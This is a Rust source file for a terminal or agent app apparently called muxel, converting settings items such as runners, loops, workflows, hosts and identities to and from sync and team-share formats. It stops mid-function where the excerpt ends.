//! Settings ⇄ sync items (protocol §4.4).
//!
//! Each runner, loop, workflow, snippet, host and identity is one item keyed by
//! its id. Appearance and keybindings are one item each with a fixed id.
//! Machine-local fields are dropped on the way out: presets travel by **name**
//! (their ids are per install), loops and workflows by **project key** (see
//! [`super::project_key`]), and a loop's or workflow's `enabled` (and a loop's
//! `last_run`) never leave the device.

use std::collections::{BTreeMap, HashMap, HashSet};

use serde::{Deserialize, Serialize};
use serde_json::Value;
use uuid::Uuid;

use super::project_key::name_from_key;
use crate::library::{LibWorkflow, WorkflowContent};
use crate::workflow::{
    ChainTrigger, ChainWhen, CommandSlot, CommandStep, DEFAULT_COMMAND_TIMEOUT_MINUTES,
    DEFAULT_STEP_TIMEOUT_MINUTES, Isolation, OnPass, ReviewStep, StepAgent, Workflow,
    WorkflowSchedule, widens_reach,
};
use crate::{
    AgentPreset, Identity, KeyBindingCfg, Loop, LoopSchedule, PostRunAction, RemoteHost, Runner,
    RunnerPlacement, Settings, Snippet,
};

#[derive(Clone, Copy, Debug, PartialEq, Eq, Hash, PartialOrd, Ord, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum Collection {
    Runners,
    Loops,
    Snippets,
    Hosts,
    Identities,
    Appearance,
    Keybindings,
    Tasks,
    Workflows,
}

impl Collection {
    pub const SETTINGS: [Collection; 8] = [
        Collection::Runners,
        Collection::Loops,
        Collection::Snippets,
        Collection::Hosts,
        Collection::Identities,
        Collection::Appearance,
        Collection::Keybindings,
        Collection::Workflows,
    ];

    /// Collections a team's `settings` scope may carry (appearance and
    /// keybindings stay personal).
    pub const TEAM_SETTINGS: [Collection; 6] = [
        Collection::Runners,
        Collection::Loops,
        Collection::Workflows,
        Collection::Snippets,
        Collection::Hosts,
        Collection::Identities,
    ];

    pub fn as_str(self) -> &'static str {
        match self {
            Collection::Runners => "runners",
            Collection::Loops => "loops",
            Collection::Snippets => "snippets",
            Collection::Hosts => "hosts",
            Collection::Identities => "identities",
            Collection::Appearance => "appearance",
            Collection::Keybindings => "keybindings",
            Collection::Tasks => "tasks",
            Collection::Workflows => "workflows",
        }
    }

    pub fn parse(s: &str) -> Option<Collection> {
        Some(match s {
            "runners" => Collection::Runners,
            "loops" => Collection::Loops,
            "snippets" => Collection::Snippets,
            "hosts" => Collection::Hosts,
            "identities" => Collection::Identities,
            "appearance" => Collection::Appearance,
            "keybindings" => Collection::Keybindings,
            "tasks" => Collection::Tasks,
            "workflows" => Collection::Workflows,
            _ => return None,
        })
    }

    /// Collections whose items execute something (they need the strictest
    /// author checks and arrive switched off from others).
    pub fn executes(self) -> bool {
        matches!(
            self,
            Collection::Runners | Collection::Loops | Collection::Workflows
        )
    }
}

/// Fixed item ids for the singleton collections.
pub const APPEARANCE_ID: Uuid = Uuid::from_u128(0x6d75_7865_6c2d_6170_7065_6172_616e_6365);
pub const KEYBINDINGS_ID: Uuid = Uuid::from_u128(0x6d75_7865_6c2d_6b65_7962_696e_6469_6e67);

#[derive(Clone, Debug, PartialEq, Serialize, Deserialize)]
pub struct RunnerItem {
    pub name: String,
    #[serde(default)]
    pub preset_name: Option<String>,
    #[serde(default)]
    pub auto_mode_presses: u8,
    #[serde(default)]
    pub prompt: String,
    /// This and `require_input` are left out at their defaults, so a runner from
    /// before them is the item it always was, and its content hash does not move.
    #[serde(default, skip_serializing_if = "RunnerPlacement::is_default")]
    pub placement: RunnerPlacement,
    #[serde(default, skip_serializing_if = "std::ops::Not::not")]
    pub require_input: bool,
}

#[derive(Clone, Debug, PartialEq, Serialize, Deserialize)]
pub struct SnippetItem {
    pub name: String,
    #[serde(default)]
    pub text: String,
    #[serde(default)]
    pub submit: bool,
}

#[derive(Clone, Debug, PartialEq, Serialize, Deserialize)]
pub struct LoopItem {
    pub name: String,
    #[serde(default)]
    pub preset_name: Option<String>,
    #[serde(default)]
    pub project_key: Option<String>,
    #[serde(default)]
    pub auto_mode_presses: u8,
    #[serde(default)]
    pub prompt: String,
    #[serde(default)]
    pub schedule: LoopSchedule,
    #[serde(default)]
    pub post_run: PostRunAction,
}

/// The newest [`WorkflowItem`] format this build reads. An item written by a
/// newer muxel (`v` above this) is never converted: see [`apply`].
pub const WORKFLOW_ITEM_VERSION: u32 = 1;

fn workflow_item_version() -> u32 {
    WORKFLOW_ITEM_VERSION
}

fn workflow_step_timeout() -> u32 {
    DEFAULT_STEP_TIMEOUT_MINUTES
}

fn workflow_command_timeout() -> u32 {
    DEFAULT_COMMAND_TIMEOUT_MINUTES
}

/// The agent behind one workflow step, by preset **name**.
#[derive(Clone, Debug, Default, PartialEq, Serialize, Deserialize)]
pub struct WorkflowStepItem {
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub preset_name: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub model: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub effort: Option<String>,
    #[serde(default)]
    pub auto_mode_presses: u8,
}

#[derive(Clone, Debug, PartialEq, Serialize, Deserialize)]
pub struct WorkflowReviewItem {
    #[serde(default)]
    pub id: Uuid,
    #[serde(default)]
    pub name: String,
    #[serde(default)]
    pub agent: WorkflowStepItem,
    #[serde(default)]
    pub prompt: String,
}

/// One command step of a workflow as it travels: what it runs, and before which
/// step (a review by its id).
#[derive(Clone, Debug, PartialEq, Serialize, Deserialize)]
pub struct WorkflowCommandItem {
    #[serde(default)]
    pub id: Uuid,
    #[serde(default)]
    pub name: String,
    #[serde(default)]
    pub command: String,
    #[serde(default)]
    pub before: CommandSlot,
    #[serde(default = "workflow_command_timeout")]
    pub timeout_minutes: u32,
    #[serde(default)]
    pub stop_on_failure: bool,
}

#[derive(Clone, Debug, PartialEq, Serialize, Deserialize)]
pub struct WorkflowChainItem {
    #[serde(default)]
    pub workflow_id: Uuid,
    #[serde(default)]
    pub when: ChainWhen,
}

/// A workflow as it travels. Its own id is the item id, so it isn't here; nor
/// are `enabled` (per computer), the local project id and name, the local preset
/// ids, or anything about runs.
#[derive(Clone, Debug, PartialEq, Serialize, Deserialize)]
pub struct WorkflowItem {
    #[serde(default = "workflow_item_version")]
    pub v: u32,
    #[serde(default)]
    pub name: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub project_key: Option<String>,
    #[serde(default)]
    pub prompt: String,
    #[serde(default)]
    pub author: WorkflowStepItem,
    #[serde(default)]
    pub reviews: Vec<WorkflowReviewItem>,
    /// Left out when there are none, so a workflow without commands is the item it
    /// always was, and its content hash does not move.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub commands: Vec<WorkflowCommandItem>,
    #[serde(default)]
    pub max_fix_rounds: u8,
    #[serde(default)]
    pub isolation: Isolation,
    #[serde(default)]
    pub schedule: WorkflowSchedule,
    #[serde(default)]
    pub only_when_changed: bool,
    #[serde(default)]
    pub max_runs_per_day: u32,
    #[serde(default = "workflow_step_timeout")]
    pub step_timeout_minutes: u32,
    #[serde(default)]
    pub on_pass: OnPass,
    #[serde(default)]
    pub task_on_changes: bool,
    #[serde(default)]
    pub keep_panes: bool,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub after: Option<WorkflowChainItem>,
}

#[derive(Clone, Debug, PartialEq, Serialize, Deserialize)]
pub struct Appearance {
    pub theme: String,
    pub theme_mode: String,
    #[serde(default)]
    pub language: Option<String>,
    pub font_family: String,
    pub font_size: f32,
    pub ui_font_size: f32,
    pub zoom: f32,
    pub pane_border: String,
    #[serde(default = "crate::default_cursor_shape")]
    pub cursor_shape: String,
    #[serde(default)]
    pub diff_split_view: bool,
    pub editor_font_family: String,
    pub editor_font_size: f32,
    pub editor_tab_size: u32,
    #[serde(default)]
    pub editor_soft_wrap: bool,
    #[serde(default)]
    pub editor_line_numbers: bool,
    #[serde(default)]
    pub editor_indent_guides: bool,
}

impl Appearance {
    pub fn from_settings(s: &Settings) -> Self {
        Self {
            theme: s.theme.clone(),
            theme_mode: s.theme_mode.clone(),
            language: s.language.clone(),
            font_family: s.font_family.clone(),
            font_size: s.font_size,
            ui_font_size: s.ui_font_size,
            zoom: s.zoom,
            pane_border: s.pane_border.clone(),
            cursor_shape: s.cursor_shape.clone(),
            diff_split_view: s.diff_split_view,
            editor_font_family: s.editor_font_family.clone(),
            editor_font_size: s.editor_font_size,
            editor_tab_size: s.editor_tab_size,
            editor_soft_wrap: s.editor_soft_wrap,
            editor_line_numbers: s.editor_line_numbers,
            editor_indent_guides: s.editor_indent_guides,
        }
    }

    pub fn apply_to(&self, s: &mut Settings) {
        s.theme = self.theme.clone();
        s.theme_mode = self.theme_mode.clone();
        s.language = self.language.clone();
        s.font_family = self.font_family.clone();
        s.font_size = self.font_size;
        s.ui_font_size = self.ui_font_size;
        s.zoom = self.zoom;
        s.pane_border = self.pane_border.clone();
        s.cursor_shape = if self.cursor_shape.is_empty() {
            crate::default_cursor_shape()
        } else {
            self.cursor_shape.clone()
        };
        s.diff_split_view = self.diff_split_view;
        s.editor_font_family = self.editor_font_family.clone();
        s.editor_font_size = self.editor_font_size;
        s.editor_tab_size = self.editor_tab_size;
        s.editor_soft_wrap = self.editor_soft_wrap;
        s.editor_line_numbers = self.editor_line_numbers;
        s.editor_indent_guides = self.editor_indent_guides;
    }
}

#[derive(Clone, Debug, Serialize, Deserialize)]
pub struct Keybindings {
    pub keybindings: Vec<KeyBindingCfg>,
    #[serde(default)]
    pub terminal_passthrough_keys: Vec<String>,
}

/// Names that a pulled item referred to but this device couldn't resolve. They
/// are re-emitted on push so one device lacking a preset or project never
/// erases the reference for everyone else. Persisted in the sync state.
#[derive(Clone, Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct Carry {
    #[serde(default)]
    pub preset_name: Option<String>,
    #[serde(default)]
    pub project_key: Option<String>,
}

/// Local lookups the conversion needs.
pub struct Resolver<'a> {
    pub presets: &'a [AgentPreset],
    /// Every local project as `(id, portable key)`, across all workspaces.
    pub projects: &'a [(Uuid, String)],
    pub carry: &'a HashMap<Uuid, Carry>,
}

/// A preset id that resolves to nothing: the app reports it as "preset was
/// deleted" instead of silently running the toolbar's agent.
pub const UNRESOLVED_PRESET: Uuid = Uuid::nil();

impl Resolver<'_> {
    fn preset_name(&self, item: Uuid, id: Option<Uuid>) -> Option<String> {
        let id = id?;
        self.presets
            .iter()
            .find(|p| p.id == id)
            .map(|p| p.name.clone())
            .or_else(|| self.carry.get(&item).and_then(|c| c.preset_name.clone()))
    }

    fn preset_id(&self, name: Option<&str>) -> Option<Uuid> {
        let name = name?;
        Some(
            self.presets
                .iter()
                .find(|p| p.name == name)
                .or_else(|| {
                    self.presets
                        .iter()
                        .find(|p| p.name.eq_ignore_ascii_case(name))
                })
                .map_or(UNRESOLVED_PRESET, |p| p.id),
        )
    }

    fn project_key(&self, item: Uuid, id: Uuid) -> Option<String> {
        self.projects
            .iter()
            .find(|(pid, _)| *pid == id)
            .map(|(_, k)| k.clone())
            .or_else(|| self.carry.get(&item).and_then(|c| c.project_key.clone()))
    }

    fn project_id(&self, key: Option<&str>) -> Option<Uuid> {
        let key = key?;
        self.projects
            .iter()
            .find(|(_, k)| k == key)
            .map(|(id, _)| *id)
    }

    /// The name a workflow step sends: its live preset's, else the name it kept
    /// because the preset isn't here. A workflow keeps these on itself, never in
    /// [`Carry`].
    fn step_preset_name(&self, agent: &StepAgent) -> Option<String> {
        agent
            .preset_id
            .and_then(|id| self.presets.iter().find(|p| p.id == id))
            .map(|p| p.name.clone())
            .or_else(|| agent.preset_name.clone())
    }

    /// The key a workflow sends: its live project's, else the key it kept
    /// because the project isn't here.
    fn workflow_project_key(&self, w: &Workflow) -> Option<String> {
        self.projects
            .iter()
            .find(|(pid, _)| *pid == w.project_id)
            .map(|(_, k)| k.clone())
            .or_else(|| w.project_key.clone())
    }
}

/// One item as extracted from local settings.
#[derive(Clone, Debug, PartialEq)]
pub struct LocalItem {
    pub collection: Collection,
    pub id: Uuid,
    pub data: Value,
}

fn to_value<T: Serialize>(t: &T) -> Value {
    serde_json::to_value(t).unwrap_or(Value::Null)
}

/// Every item of `collections` currently in `settings`.
pub fn extract(settings: &Settings, r: &Resolver, collections: &[Collection]) -> Vec<LocalItem> {
    let mut out = Vec::new();
    for &c in collections {
        match c {
            Collection::Runners => out.extend(settings.runners.iter().map(|x| LocalItem {
                collection: c,
                id: x.id,
                data: to_value(&RunnerItem {
                    name: x.name.clone(),
                    preset_name: r.preset_name(x.id, x.preset_id),
                    auto_mode_presses: x.auto_mode_presses,
                    prompt: x.prompt.clone(),
                    placement: x.placement,
                    require_input: x.require_input,
                }),
            })),
            Collection::Snippets => out.extend(settings.snippets.iter().map(|x| LocalItem {
                collection: c,
                id: x.id,
                data: to_value(&SnippetItem {
                    name: x.name.clone(),
                    text: x.text.clone(),
                    submit: x.submit,
                }),
            })),
            Collection::Loops => out.extend(settings.loops.iter().map(|x| LocalItem {
                collection: c,
                id: x.id,
                data: to_value(&LoopItem {
                    name: x.name.clone(),
                    preset_name: r.preset_name(x.id, x.preset_id),
                    project_key: r.project_key(x.id, x.project_id),
                    auto_mode_presses: x.auto_mode_presses,
                    prompt: x.prompt.clone(),
                    schedule: x.schedule,
                    post_run: x.post_run,
                }),
            })),
            Collection::Workflows => out.extend(settings.workflows.iter().map(|x| LocalItem {
                collection: c,
                id: x.id,
                data: to_value(&workflow_item(x, r)),
            })),
            Collection::Hosts => out.extend(settings.remotes.iter().map(|x| LocalItem {
                collection: c,
                id: x.id,
                data: to_value(x),
            })),
            Collection::Identities => out.extend(settings.identities.iter().map(|x| LocalItem {
                collection: c,
                id: x.id,
                data: to_value(x),
            })),
            Collection::Appearance => out.push(LocalItem {
                collection: c,
                id: APPEARANCE_ID,
                data: to_value(&Appearance::from_settings(settings)),
            }),
            Collection::Keybindings => out.push(LocalItem {
                collection: c,
                id: KEYBINDINGS_ID,
                data: to_value(&Keybindings {
                    keybindings: settings.keybindings.clone(),
                    terminal_passthrough_keys: settings.terminal_passthrough_keys.clone(),
                }),
            }),
            Collection::Tasks => {}
        }
    }
    out
}

fn step_item(agent: &StepAgent, r: &Resolver) -> WorkflowStepItem {
    WorkflowStepItem {
        preset_name: r.step_preset_name(agent),
        model: agent.model.clone(),
        effort: agent.effort.clone(),
        auto_mode_presses: agent.auto_mode_presses,
    }
}

/// A workflow as it goes on the wire.
fn workflow_item(w: &Workflow, r: &Resolver) -> WorkflowItem {
    WorkflowItem {
        v: WORKFLOW_ITEM_VERSION,
        name: w.name.clone(),
        project_key: r.workflow_project_key(w),
        prompt: w.prompt.clone(),
        author: step_item(&w.author, r),
        reviews: w
            .reviews
            .iter()
            .map(|review| WorkflowReviewItem {
                id: review.id,
                name: review.name.clone(),
                agent: step_item(&review.agent, r),
                prompt: review.prompt.clone(),
            })
            .collect(),
        commands: w
            .commands
            .iter()
            .map(|command| WorkflowCommandItem {
                id: command.id,
                name: command.name.clone(),
                command: command.command.clone(),
                before: command.before,
                timeout_minutes: command.timeout_minutes,
                stop_on_failure: command.stop_on_failure,
            })
            .collect(),
        max_fix_rounds: w.max_fix_rounds,
        isolation: w.isolation,
        schedule: w.schedule.clone(),
        only_when_changed: w.only_when_changed,
        max_runs_per_day: w.max_runs_per_day,
        step_timeout_minutes: w.step_timeout_minutes,
        on_pass: w.on_pass,
        task_on_changes: w.task_on_changes,
        keep_panes: w.keep_panes,
        after: w.after.as_ref().map(|a| WorkflowChainItem {
            workflow_id: a.workflow_id,
            when: a.when,
        }),
    }
}

/// What applying a remote item did, for the app's feed and the sync state.
#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct Applied {
    /// Settings changed.
    pub changed: bool,
    /// References that didn't resolve here and must be carried (see [`Carry`]).
    pub carry: Option<Carry>,
    /// A loop arrived new on this device and was left switched off.
    pub new_loop_off: bool,
    /// A workflow arrived new on this device and was left switched off.
    pub new_workflow_off: bool,
    /// A workflow that was on here was switched off by this update: it widened
    /// what the workflow may do, its project isn't here, or it was written by a
    /// newer muxel.
    pub workflow_switched_off: bool,
    /// A workflow item was written by a newer muxel than this one and was not
    /// converted (with or without a local copy). Sync must neither overwrite
    /// nor delete it: see `ScopeState::too_new`.
    pub too_new: bool,
    /// The local item this one replaced by adoption (same name, never synced).
    pub adopted_from: Option<Uuid>,
}

#[derive(Debug, PartialEq, Eq)]
pub struct ApplyError(pub String);

fn from_value<T: for<'de> Deserialize<'de>>(v: &Value) -> Result<T, ApplyError> {
    serde_json::from_value(v.clone()).map_err(|e| ApplyError(e.to_string()))
}

fn upsert<T: Clone>(list: &mut Vec<T>, id_of: impl Fn(&T) -> Uuid, id: Uuid, item: T) -> bool {
    if let Some(slot) = list.iter_mut().find(|x| id_of(x) == id) {
        *slot = item;
    } else {
        list.push(item);
    }
    true
}

/// Apply one remote item (`data = None` = deleted) to `settings`.
/// `is_synced(id)` says whether a local id has ever been synced; an unsynced
/// local runner or snippet with the same name as a new remote one is replaced
/// by it rather than duplicated (fresh installs seed identical built-ins with
/// different ids).
pub fn apply(
    settings: &mut Settings,
    r: &Resolver,
    collection: Collection,
    id: Uuid,
    data: Option<&Value>,
    is_synced: &dyn Fn(Uuid) -> bool,
) -> Result<Applied, ApplyError> {
    let mut applied = Applied::default();
    let Some(data) = data else {
        let before = count(settings, collection);
        match collection {
            Collection::Runners => settings.runners.retain(|x| x.id != id),
            Collection::Snippets => settings.snippets.retain(|x| x.id != id),
            Collection::Loops => settings.loops.retain(|x| x.id != id),
            Collection::Workflows => settings.workflows.retain(|x| x.id != id),
            Collection::Hosts => settings.remotes.retain(|x| x.id != id),
            Collection::Identities => settings.identities.retain(|x| x.id != id),
            Collection::Appearance | Collection::Keybindings | Collection::Tasks => {}
        }
        applied.changed = before != count(settings, collection);
        return Ok(applied);
    };
    match collection {
        Collection::Runners => {
            let item: RunnerItem = from_value(data)?;
            let preset_id = r.preset_id(item.preset_name.as_deref());
            if preset_id == Some(UNRESOLVED_PRESET) {
                applied.carry = Some(Carry {
                    preset_name: item.preset_name.clone(),
                    project_key: None,
                });
            }
            // Adopt only an identical copy: a customized local "Review" is kept
            // beside the remote one rather than silently replaced.
            applied.adopted_from = adopt(&mut settings.runners, id, is_synced, |x| {
                (
                    x.id,
                    x.name == item.name
                        && x.prompt == item.prompt
                        && x.auto_mode_presses == item.auto_mode_presses
                        && x.placement == item.placement
                        && x.require_input == item.require_input,
                )
            });
            if let Some(old) = applied.adopted_from
                && let Some(x) = settings.runners.iter_mut().find(|x| x.id == old)
            {
                x.id = id;
            }
            let runner = Runner {
                id,
                name: item.name,
                preset_id,
                auto_mode_presses: item.auto_mode_presses,
                prompt: item.prompt,
                placement: item.placement,
                require_input: item.require_input,
            };
            applied.changed = upsert(&mut settings.runners, |x| x.id, id, runner);
        }
        Collection::Snippets => {
            let item: SnippetItem = from_value(data)?;
            applied.adopted_from = adopt(&mut settings.snippets, id, is_synced, |x| {
                (
                    x.id,
                    x.name == item.name && x.text == item.text && x.submit == item.submit,
                )
            });
            if let Some(old) = applied.adopted_from
                && let Some(x) = settings.snippets.iter_mut().find(|x| x.id == old)
            {
                x.id = id;
            }
            let snippet = Snippet {
                id,
                name: item.name,
                text: item.text,
                submit: item.submit,
            };
            applied.changed = upsert(&mut settings.snippets, |x| x.id, id, snippet);
        }
        Collection::Loops => {
            let item: LoopItem = from_value(data)?;
            let preset_id = r.preset_id(item.preset_name.as_deref());
            let project_id = r.project_id(item.project_key.as_deref());
            let mut carry = Carry::default();
            if preset_id == Some(UNRESOLVED_PRESET) {
                carry.preset_name = item.preset_name.clone();
            }
            if project_id.is_none() && item.project_key.is_some() {
                carry.project_key = item.project_key.clone();
            }
            if carry != Carry::default() {
                applied.carry = Some(carry);
            }
            let existing = settings.loops.iter().find(|x| x.id == id).cloned();
            let (enabled, last_run, local_project) = match &existing {
                Some(x) => (x.enabled, x.last_run, Some(x.project_id)),
                None => {
                    applied.new_loop_off = true;
                    (false, None, None)
                }
            };
            let l = Loop {
                id,
                name: item.name,
                preset_id,
                // An unresolved project keeps whatever the device had (or nil,
                // which never fires); the loop can't run until one is picked.
                project_id: project_id.or(local_project).unwrap_or(Uuid::nil()),
                auto_mode_presses: item.auto_mode_presses,
                prompt: item.prompt,
                schedule: item.schedule,
                post_run: item.post_run,
                // Never armed by a pull: a loop arriving on a device is off,
                // and an update keeps the device's own choice.
                enabled: enabled && project_id.or(local_project).is_some(),
                last_run,
            };
            applied.changed = upsert(&mut settings.loops, |x| x.id, id, l);
        }
        Collection::Workflows => apply_workflow(settings, r, id, data, &mut applied)?,
        Collection::Hosts => {
            let mut host: RemoteHost = from_value(data)?;
            host.id = id;
            applied.changed = upsert(&mut settings.remotes, |x| x.id, id, host);
        }
        Collection::Identities => {
            let mut ident: Identity = from_value(data)?;
            ident.id = id;
            applied.changed = upsert(&mut settings.identities, |x| x.id, id, ident);
        }
        Collection::Appearance => {
            let a: Appearance = from_value(data)?;
            applied.changed = Appearance::from_settings(settings) != a;
            a.apply_to(settings);
        }
        Collection::Keybindings => {
            let k: Keybindings = from_value(data)?;
            settings.keybindings = k.keybindings;
            settings.terminal_passthrough_keys = k.terminal_passthrough_keys;
            applied.changed = true;
        }
        Collection::Tasks => return Err(ApplyError("tasks are not settings".into())),
    }
    Ok(applied)
}

/// A wire step back to a local one: the preset by name, and a name this device
/// can't resolve kept on the step so the next push still sends it.
fn step_agent(item: WorkflowStepItem, r: &Resolver) -> StepAgent {
    let preset_id = r.preset_id(item.preset_name.as_deref());
    StepAgent {
        preset_id,
        preset_name: match preset_id {
            Some(UNRESOLVED_PRESET) => item.preset_name,
            _ => None,
        },
        model: item.model,
        effort: item.effort,
        auto_mode_presses: item.auto_mode_presses,
    }
}

/// Whether `data` is a workflow item written by a newer muxel than this one.
/// Read off the raw value so an item whose shape has changed is still told
/// apart from a malformed one.
fn is_newer_workflow(data: &Value) -> bool {
    data.get("v")
        .and_then(Value::as_u64)
        .is_some_and(|v| v > u64::from(WORKFLOW_ITEM_VERSION))
}

/// The upsert half of [`apply`] for workflows. What a device does with a
/// workflow is its own business: one that arrives new is off, and an update
/// keeps the device's choice unless it could now do something the old one
/// couldn't (see [`widens_reach`]) or has no project here.
fn apply_workflow(
    settings: &mut Settings,
    r: &Resolver,
    id: Uuid,
    data: &Value,
    applied: &mut Applied,
) -> Result<(), ApplyError> {
    if is_newer_workflow(data) {
        applied.too_new = true;
        // Not ours to read: leave the local copy as it is, except that what it
        // does must stop until this muxel is updated.
        if let Some(w) = settings
            .workflows
            .iter_mut()
            .find(|x| x.id == id && x.enabled)
        {
            w.enabled = false;
            applied.changed = true;
            applied.workflow_switched_off = true;
        }
        return Ok(());
    }
    let item: WorkflowItem = from_value(data)?;
    let existing = settings.workflows.iter().find(|x| x.id == id).cloned();

    let resolved = r.project_id(item.project_key.as_deref());
    let (project_id, project_key) = match resolved {
        Some(project) => (project, None),
        // An unresolved project keeps whatever the device had (or nil, which
        // never runs); the workflow can't run until one is picked. The key is
        // kept as sent so the next push still says which project it wants.
        None => (
            existing.as_ref().map_or(Uuid::nil(), |x| x.project_id),
            item.project_key.clone(),
        ),
    };
    let project_name = match (&existing, &item.project_key, resolved) {
        (Some(x), _, _) => x.project_name.clone(),
        (None, Some(key), None) => name_from_key(key),
        (None, _, _) => String::new(),
    };

    let mut w = Workflow {
        id,
        name: item.name,
        project_id,
        project_key,
        project_name,
        prompt: item.prompt,
        author: step_agent(item.author, r),
        reviews: item
            .reviews
            .into_iter()
            .map(|review| ReviewStep {
                id: review.id,
                name: review.name,
                agent: step_agent(review.agent, r),
                prompt: review.prompt,
            })
            .collect(),
        commands: item
            .commands
            .into_iter()
            .map(|command| CommandStep {
                id: command.id,
                name: command.name,
                command: command.command,
                before: command.before,
                timeout_minutes: command.timeout_minutes,
                stop_on_failure: command.stop_on_failure,
            })
            .collect(),
        max_fix_rounds: item.max_fix_rounds,
        isolation: item.isolation,
        schedule: item.schedule,
        only_when_changed: item.only_when_changed,
        max_runs_per_day: item.max_runs_per_day,
        step_timeout_minutes: item.step_timeout_minutes,
        on_pass: item.on_pass,
        task_on_changes: item.task_on_changes,
        // Kept as sent even when that workflow isn't here: it may arrive later.
        after: item.after.map(|a| ChainTrigger {
            workflow_id: a.workflow_id,
            when: a.when,
        }),
        keep_panes: item.keep_panes,
        // Never switched on by a pull.
        enabled: false,
    };
    match &existing {
        None => applied.new_workflow_off = true,
        Some(old) => {
            w.enabled = old.enabled && !project_id.is_nil() && !widens_reach(old, &w);
            applied.workflow_switched_off = old.enabled && !w.enabled;
        }
    }
    applied.changed = upsert(&mut settings.workflows, |x| x.id, id, w);
    Ok(())
}

/// The id of an unsynced local item that a new remote item `id` should adopt:
/// none when `id` already exists locally.
fn adopt<T>(
    list: &mut [T],
    id: Uuid,
    is_synced: &dyn Fn(Uuid) -> bool,
    probe: impl Fn(&T) -> (Uuid, bool),
) -> Option<Uuid> {
    if list.iter().any(|x| probe(x).0 == id) {
        return None;
    }
    list.iter()
        .map(&probe)
        .find(|(local, same)| *same && !is_synced(*local))
        .map(|(local, _)| local)
}

fn count(s: &Settings, c: Collection) -> usize {
    match c {
        Collection::Runners => s.runners.len(),
        Collection::Snippets => s.snippets.len(),
        Collection::Loops => s.loops.len(),
        Collection::Workflows => s.workflows.len(),
        Collection::Hosts => s.remotes.len(),
        Collection::Identities => s.identities.len(),
        _ => 0,
    }
}

/// What is sent when `data`, an item of `collection` as [`extract`] made it, is
/// shared with a team. Every collection but workflows goes as it is. A workflow
/// goes with its command steps, which a member is shown and approves, and without
/// what a team copy never carries, since each member decides it when switching
/// the workflow on: the project it runs in (`project_key`), its
/// `isolation` (back to the default), what happens on a pass (`on_pass`, back
/// to nothing), `task_on_changes` and the workflow it chains `after`. Data that
/// is not a workflow item goes as it is.
///
/// Every field of the item is named below, so a field added to the wire format
/// does not compile until it is decided whether a team copy carries it.
pub fn team_share_data(collection: Collection, data: Value) -> Value {
    if collection != Collection::Workflows {
        return data;
    }
    let Ok(item) = serde_json::from_value::<WorkflowItem>(data.clone()) else {
        return data;
    };
    let WorkflowItem {
        v,
        name,
        project_key: _,
        prompt,
        author,
        reviews,
        commands,
        max_fix_rounds,
        isolation: _,
        schedule,
        only_when_changed,
        max_runs_per_day,
        step_timeout_minutes,
        on_pass: _,
        task_on_changes: _,
        keep_panes,
        after: _,
    } = item;
    to_value(&WorkflowItem {
        v,
        name,
        project_key: None,
        prompt,
        author,
        reviews,
        commands,
        max_fix_rounds,
        isolation: Isolation::default(),
        schedule,
        only_when_changed,
        max_runs_per_day,
        step_timeout_minutes,
        on_pass: OnPass::default(),
        task_on_changes: false,
        keep_panes,
        after: None,
    })
}

/// The workflows of a team's items that [`WorkflowContent::from_item`] accepts,
/// by lower-cased name, then id. None is merged with another of the same name:
/// an item's id, not its name, is its identity.
fn team_workflows(items: &BTreeMap<String, Vec<(Uuid, Value)>>) -> Vec<LibWorkflow> {
    let mut workflows: Vec<LibWorkflow> = items
        .get(Collection::Workflows.as_str())
        .into_iter()
        .flatten()
        .filter_map(|(id, data)| {
            let item = serde_json::from_value::<WorkflowItem>(data.clone()).ok()?;
            let (name, content) = WorkflowContent::from_item(item)?;
            Some(LibWorkflow {
                id: *id,
                name,
                content,
            })
        })
        .collect();
    workflows.sort_by(|a, b| {
        a.name
            .to_lowercase()
            .cmp(&b.name.to_lowercase())
            .then(a.id.cmp(&b.id))
    });
    workflows
}

/// A team's shared runners, snippets, loops and workflows as a library section
/// (see `LibraryHub::set_cloud_library`), cleaned like a git library's text.
/// Snippets, runners and loops are sorted by name; among items sharing a name
/// the one with the lowest id is kept, so every device shows the same one.
/// Workflows are sorted by lower-cased name, then id, and all are kept: an
/// item's id, not its name, is its identity (see `WorkflowContent::from_item`
/// for what discards one). Unreadable or nameless items are dropped, silently,
/// without counting toward `discarded`. `items` is collection name →
/// `(item id, data)`.
pub fn team_library(items: &BTreeMap<String, Vec<(Uuid, Value)>>) -> crate::library::ParsedLibrary {
    use crate::library::sanitize::sanitize;
    use crate::library::{
        LibLoop, LibRunner, LibSnippet, LoopContent, ParsedLibrary, RunnerContent,
    };
    fn read<T: serde::de::DeserializeOwned>(
        items: &BTreeMap<String, Vec<(Uuid, Value)>>,
        collection: Collection,
        name: impl Fn(&T) -> &str,
    ) -> Vec<(String, T)> {
        let mut out: Vec<(String, Uuid, T)> = items
            .get(collection.as_str())
            .into_iter()
            .flatten()
            .filter_map(|(id, v)| {
                serde_json::from_value::<T>(v.clone())
                    .ok()
                    .map(|t| (*id, t))
            })
            .map(|(id, t)| (sanitize(name(&t)).trim().to_string(), id, t))
            .filter(|(n, _, _)| !n.is_empty())
            .collect();
        out.sort_by(|a, b| {
            a.0.to_lowercase()
                .cmp(&b.0.to_lowercase())
                .then(a.1.cmp(&b.1))
        });
        let mut seen = HashSet::new();
        out.into_iter()
            .filter(|(n, _, _)| seen.insert(n.clone()))
            .map(|(n, _, t)| (n, t))
            .collect()
    }
    let preset = |p: &Option<String>| {
        p.as_deref()
            .map(|p| sanitize(p).trim().to_string())
            .filter(|p| !p.is_empty())
    };
    ParsedLibrary {
        snippets: read::<SnippetItem>(items, Collection::Snippets, |s| &s.name)
            .into_iter()
            .map(|(name, s)| LibSnippet {
                name,
                text: sanitize(&s.text),
                submit: s.submit,
            })
            .collect(),
        runners: read::<RunnerItem>(items, Collection::Runners, |r| &r.name)
            .into_iter()
            .map(|(name, r)| LibRunner {
                name,
                content: RunnerContent {
                    prompt: sanitize(&r.prompt),
                    preset: preset(&r.preset_name),
                    auto_mode_presses: r.auto_mode_presses,
                    placement: r.placement,
                    require_input: r.require_input,
                },
            })
            .collect(),
        loops: read::<LoopItem>(items, Collection::Loops, |l| &l.name)
            .into_iter()
            .map(|(name, l)| LibLoop {
                name,
